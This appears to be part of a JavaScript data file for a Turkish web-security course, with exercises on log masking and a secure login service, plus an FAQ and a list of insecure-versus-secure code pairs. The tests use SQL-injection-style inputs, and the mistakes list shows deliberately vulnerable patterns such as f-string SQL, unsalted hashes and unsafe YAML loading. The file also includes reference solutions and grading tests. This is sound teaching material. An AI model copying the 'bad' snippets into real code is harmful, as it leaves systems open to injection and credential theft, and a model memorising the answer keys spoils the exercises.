      why: 'eval\'in yerine "yasaklıları ayıkla" yaklaşımı her zaman bir kaçış yolu bırakır; ağaç üzerinde izin listesiyle yürümek ise yalnız tanımladığın dili çalıştırır. Üs alma gibi masum görünen işlemler bile kaynak tüketimiyle (DoS) saldırıya dönüşebilir.' },
    { id: 'web-guvenlik-12',
      t: 'code',
      stage: 'Meydan okuma',
      diff: 3,
      q: '<p>Log satırlarına gizli bilgi sızıyor. <code>log_temizle(satir)</code> fonksiyonunu yaz; şu dönüşümleri uygulayıp temiz satırı döndürsün:</p><ul><li><code>parola=...</code>, <code>password=...</code>, <code>token=...</code> (anahtar büyük/küçük harf duyarsız): değer boşluk, <code>&amp;</code> ya da satır sonuna kadar <code>***</code> olur → <code>parola=***</code></li><li><code>Authorization: Bearer XXXXX</code> → <code>Authorization: Bearer ***</code></li><li>13-19 haneli kart numaraları (arada boşluk ya da tire olabilir): yalnız son 4 hane kalır, önüne <code>**** </code> → <code>**** 1234</code></li><li>11 haneli TC kimlik numaraları (sözcük sınırında, başka rakama bitişik olmayan): <code>***********</code> (11 yıldız)</li></ul>',
      start: 'import re\n\ndef log_temizle(satir):\n    return satir\n',
      sol: 'import re\n\nANAHTAR = re.compile(r"(?i)\\b(parola|password|token)=([^\\s&]+)")\nBEARER = re.compile(r"(?i)(Authorization:\\s*Bearer\\s+)\\S+")\nKART = re.compile(r"(?<!\\d)(?:\\d[ -]?){12,18}\\d(?!\\d)")\nTC = re.compile(r"(?<!\\d)\\d{11}(?!\\d)")\n\ndef _kart(m):\n    rakamlar = re.sub(r"\\D", "", m.group(0))\n    if not 13 <= len(rakamlar) <= 19:\n        return m.group(0)\n    return "**** " + rakamlar[-4:]\n\ndef log_temizle(satir):\n    satir = ANAHTAR.sub(lambda m: m.group(1) + "=***", satir)\n    satir = BEARER.sub(lambda m: m.group(1) + "***", satir)\n    satir = TC.sub("*" * 11, satir)\n    satir = KART.sub(_kart, satir)\n    return satir\n',
      tests: 'assert log_temizle("GET /giris?kullanici=ayse&parola=Gizli123&dil=tr") == "GET /giris?kullanici=ayse&parola=***&dil=tr", "parola değeri & öncesine kadar maskelenmeli"\nassert log_temizle("PASSWORD=abc TOKEN=xyz") == "PASSWORD=*** TOKEN=***", "anahtar adı harf duyarsız"\nassert log_temizle("Authorization: Bearer eyJhbGciOi.abc.def istek ok") == "Authorization: Bearer *** istek ok", "Bearer token maskelenmeli"\nassert log_temizle("ödeme kart=4543 1234 5678 9012 tutar=150") == "ödeme kart=**** 9012 tutar=150", "boşluklu kart numarası"\nassert log_temizle("kart 4543-1234-5678-9012") == "kart **** 9012", "tireli kart numarası"\nassert log_temizle("musteri tc 12345678901 basvuru") == "musteri tc *********** basvuru", "TC 11 yıldız olmalı"\nassert log_temizle("siparis 2025 adet 3 tutar 1499.90") == "siparis 2025 adet 3 tutar 1499.90", "zararsız sayılar değişmemeli"\nassert log_temizle("telefon 05321234567") == "telefon ***********", "11 haneli her numara TC gibi maskelenir (temkinli davranış)"\n',
      hints: ['Her kural için ayrı derlenmiş regex; sırayla uygula.', 'Kart için (?&lt;!\\d)(?:\\d[ -]?){12,18}\\d(?!\\d) kalıbı boşluk/tire içeren 13-19 rakamı yakalar; eşleşmeden rakamları re.sub(r"\\D", "", ...) ile çıkar.', 'TC kuralını kart kuralından önce uygula ki bitişik 11 rakam karta dönüşmesin; ya da tersi için sınırları dikkatle kur.'],
      why: 'Gizli bilgi maskelemesi log toplayıcıya gönderilmeden önce, uygulamanın içinde yapılmalıdır; log sistemleri genellikle geniş bir ekibe açıktır. Temkinli (fazla maskeleyen) kural, eksik maskeleyen kuraldan iyidir.' },
    { id: 'web-guvenlik-13',
      t: 'code',
      stage: 'Mini proje',
      diff: 3,
      q: '<p>Ilgaz Bank için güvenli bir <code>KullaniciServisi(db)</code> sınıfı yaz. Tablo hazır: <code>kullanici(ad TEXT PRIMARY KEY, kayit TEXT, hatali INTEGER)</code>.</p><ul><li><code>kaydol(ad, parola)</code>: <code>ad</code> 3-20 karakter, yalnız küçük harf, rakam ve alt çizgi (<code>^[a-z0-9_]{3,20}$</code>); parola en az 10 karakter, en az bir harf ve bir rakam içermeli. Kural ihlalinde <code>ValueError</code>. Ad zaten varsa <code>ValueError("kayıtlı")</code>. Parolayı <code>pbkdf2_sha256$tur$tuz$ozet</code> biçiminde (tur = <code>self.tur</code>, varsayılan 5000) sakla.</li><li><code>giris(ad, parola)</code>: başarılıysa <code>True</code> ve hatalı sayacını sıfırlar; yanlış parolada sayacı artırıp <code>False</code>. Sayaç 3\'e ulaşmış hesap <b>kilitlidir</b>: doğru parolada bile <code>False</code>. Olmayan kullanıcıda <code>False</code>.</li><li><code>kilit_ac(ad)</code>: sayacı sıfırlar.</li></ul><p>Tüm SQL parametreli olsun; karşılaştırmada <code>hmac.compare_digest</code> kullan.</p>',
      start: 'import sqlite3, hashlib, hmac, secrets, re\n\ndef yeni_db():\n    db = sqlite3.connect(":memory:")\n    db.execute("CREATE TABLE kullanici (ad TEXT PRIMARY KEY, kayit TEXT, hatali INTEGER)")\n    return db\n\nclass KullaniciServisi:\n    def __init__(self, db, tur=5000):\n        self.db = db\n        self.tur = tur\n\n    # TODO: kaydol, giris, kilit_ac\n',
      sol: 'import sqlite3, hashlib, hmac, secrets, re\n\ndef yeni_db():\n    db = sqlite3.connect(":memory:")\n    db.execute("CREATE TABLE kullanici (ad TEXT PRIMARY KEY, kayit TEXT, hatali INTEGER)")\n    return db\n\nAD_KALIBI = re.compile(r"^[a-z0-9_]{3,20}$")\nKILIT_ESIGI = 3\n\nclass KullaniciServisi:\n    def __init__(self, db, tur=5000):\n        self.db = db\n        self.tur = tur\n\n    def _ozetle(self, parola, tuz, tur):\n        return hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, tur)\n\n    def kaydol(self, ad, parola):\n        if not AD_KALIBI.fullmatch(ad):\n            raise ValueError("geçersiz kullanıcı adı")\n        if len(parola) < 10 or not re.search(r"[^\\W\\d_]", parola) or not re.search(r"\\d", parola):\n            raise ValueError("zayıf parola")\n        if self.db.execute("SELECT 1 FROM kullanici WHERE ad = ?", (ad,)).fetchone():\n            raise ValueError("kayıtlı")\n        tuz = secrets.token_bytes(16)\n        ozet = self._ozetle(parola, tuz, self.tur)\n        kayit = f"pbkdf2_sha256${self.tur}${tuz.hex()}${ozet.hex()}"\n        self.db.execute("INSERT INTO kullanici VALUES (?, ?, 0)", (ad, kayit))\n\n    def giris(self, ad, parola):\n        satir = self.db.execute("SELECT kayit, hatali FROM kullanici WHERE ad = ?", (ad,)).fetchone()\n        if satir is None:\n            return False\n        kayit, hatali = satir\n        if hatali >= KILIT_ESIGI:\n            return False\n        _, tur, tuz_hex, ozet_hex = kayit.split("$")\n        aday = self._ozetle(parola, bytes.fromhex(tuz_hex), int(tur))\n        if hmac.compare_digest(aday.hex(), ozet_hex):\n            self.db.execute("UPDATE kullanici SET hatali = 0 WHERE ad = ?", (ad,))\n            return True\n        self.db.execute("UPDATE kullanici SET hatali = hatali + 1 WHERE ad = ?", (ad,))\n        return False\n\n    def kilit_ac(self, ad):\n        self.db.execute("UPDATE kullanici SET hatali = 0 WHERE ad = ?", (ad,))\n',
      tests: 'db = yeni_db()\ns = KullaniciServisi(db)\ns.kaydol("ayse_k", "Anadolu2025x")\nkayit = db.execute("SELECT kayit FROM kullanici WHERE ad = \\\'ayse_k\\\'").fetchone()[0]\nassert kayit.startswith("pbkdf2_sha256$5000$") and "Anadolu2025x" not in kayit, "parola özetlenmiş biçimde saklanmalı"\nfor ad, p in [("Ayse", "Anadolu2025x"), ("ay", "Anadolu2025x"), ("ali; --", "Anadolu2025x"), ("veli", "kisa1"), ("veli", "sadeceharfler"), ("veli", "1234567890")]:\n    try:\n        s.kaydol(ad, p)\n        assert False, f"{ad!r}/{p!r} reddedilmeliydi"\n    except ValueError:\n        pass\ntry:\n    s.kaydol("ayse_k", "BaskaParola99")\n    assert False, "aynı ad ikinci kez kaydedilmemeli"\nexcept ValueError as e:\n    assert str(e) == "kayıtlı", "mevcut ad için ValueError(\\\'kayıtlı\\\')"\nassert s.giris("ayse_k", "Anadolu2025x") is True, "doğru parola True"\nassert s.giris("yok_boyle", "Anadolu2025x") is False, "olmayan kullanıcı False"\nassert s.giris("ayse_k\\\' --", "x") is False, "enjeksiyon denemesi False"\nassert [s.giris("ayse_k", "yanlis") for _ in range(3)] == [False] * 3, "yanlış parola False"\nassert s.giris("ayse_k", "Anadolu2025x") is False, "3 hatalı denemeden sonra hesap kilitli: doğru parola da False"\ns.kilit_ac("ayse_k")\nassert s.giris("ayse_k", "Anadolu2025x") is True, "kilit açılınca giriş yapılabilmeli"\ns.giris("ayse_k", "yanlis"); s.giris("ayse_k", "yanlis"); s.giris("ayse_k", "Anadolu2025x"); s.giris("ayse_k", "yanlis")\nassert s.giris("ayse_k", "Anadolu2025x") is True, "başarılı giriş sayacı sıfırlamalı"\nassert "compare_digest" in __source__, "hmac.compare_digest kullan"\ns.kaydol("sinir_10", "Anadolu202")\nassert s.giris("sinir_10", "Anadolu202") is True, "Sınır: tam 10 karakterlik parola geçerli (\'en az 10\')"\n',
      hints: ['Doğrulamaları sırayla yap: ad kalıbı (fullmatch), parola kuralları, sonra veritabanında var mı.', 'Kilit kontrolünü parola kontrolünden ÖNCE yap; böylece kilitli hesapta parola denemesi bilgi vermez.', 'Sayaç güncellemesini SQL\'de yap: UPDATE ... SET hatali = hatali + 1 WHERE ad = ?'],
      why: 'Gerçek bir giriş servisi birkaç savunmayı birleştirir: izin listesiyle girdi doğrulama, parola politikası, tuzlu yavaş özet, parametreli sorgu, sabit zamanlı karşılaştırma ve kaba kuvvete karşı hesap kilitleme. Biri eksikse zincir zayıflar.' }
  ],
  faq: [
    { q: 'ORM kullanıyorsam SQL enjeksiyonunu dert etmeli miyim?',
      a: 'Normal ORM sorgularında (filter, select) değerler parametreyle gider ve güvendesin. Risk, raw(), text(), extra() gibi ham SQL kapılarında ve dinamik sütun/tablo adlarında başlar. Oralarda değer için parametre, tanımlayıcı için izin listesi kullan.' },
    { q: 'Parolayı şifrelesem (AES) özetlemekten daha iyi olmaz mı?',
      a: 'Hayır. Şifreleme geri çözülebilir; anahtar sızarsa tüm parolalar düz metne döner. Parola doğrulamak için geri çözmeye hiç gerek yok: aynı tuzla yeniden özetleyip karşılaştırırsın. Bu yüzden tek yönlü, yavaş, tuzlu özet kullanılır.' },
    { q: 'JWT\'yi localStorage\'da mı, çerezde mi saklamalıyım?',
      a: 'localStorage\'daki token, sayfada çalışan herhangi bir XSS betiği tarafından okunabilir. HttpOnly, Secure, SameSite işaretli çerez JavaScript\'ten okunamaz; ama bu kez CSRF korumasını düşünmen gerekir. Kurumsal web uygulamalarında genellikle HttpOnly çerez + CSRF token tercih edilir.' },
    { q: 'Takma adlandırılmış veri hâlâ kişisel veri midir?',
      a: 'Evet. Anahtar sende olduğu sürece kişiyle yeniden ilişkilendirilebilir; bu yüzden KVKK kapsamında kişisel veri sayılır ve korunur. Anonim veri ise hiçbir ek bilgiyle kişiye bağlanamayan veridir; genelleme, gürültü ekleme ve küçük grupları bastırma gibi ek teknikler gerektirir.' }
  ],
  mistakes: [
    { why: 'f-string ile kurulan SQL, kullanıcının tırnak kapatıp kendi SQL\'ini çalıştırmasına izin verir.',
      bad: 'db.execute(f"SELECT * FROM hesap WHERE no = \'{no}\'")',
      good: 'db.execute("SELECT * FROM hesap WHERE no = ?", (no,))' },
    { why: 'random tahmin edilebilir bir üreteçtir; güvenlik amaçlı token için secrets kullanılır.',
      bad: 'import random\nkod = "".join(random.choice("0123456789") for _ in range(6))',
      good: 'import secrets\nkod = "".join(secrets.choice("0123456789") for _ in range(6))\ntoken = secrets.token_urlsafe(32)' },
    { why: 'Tek tur, tuzsuz SHA-256 çok hızlıdır ve aynı parolalar aynı özeti üretir; kaba kuvvete ve hazır tablolara açıktır.',
      bad: 'ozet = hashlib.sha256(parola.encode()).hexdigest()',
      good: 'tuz = secrets.token_bytes(16)\nozet = hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, 600_000)' },
    { why: 'Metin olarak startswith, kök klasörle aynı önekle başlayan kardeş klasörleri ve .. ile çıkışları yakalamaz.',
      bad: 'yol = os.path.join(KOK, ad)\nif yol.startswith(KOK):\n    return open(yol).read()',
      good: 'yol = (KOK / ad).resolve()\nif yol.is_relative_to(KOK.resolve()):\n    return yol.read_text()' },
    { why: 'yaml.load tam yükleyiciyle Python nesnesi kurabilir; dış kaynaklı YAML için safe_load kullanılır.',
      bad: 'ayar = yaml.load(dosya.read(), Loader=yaml.Loader)',
      good: 'ayar = yaml.safe_load(dosya.read())' }
  ] }
);
})(window);
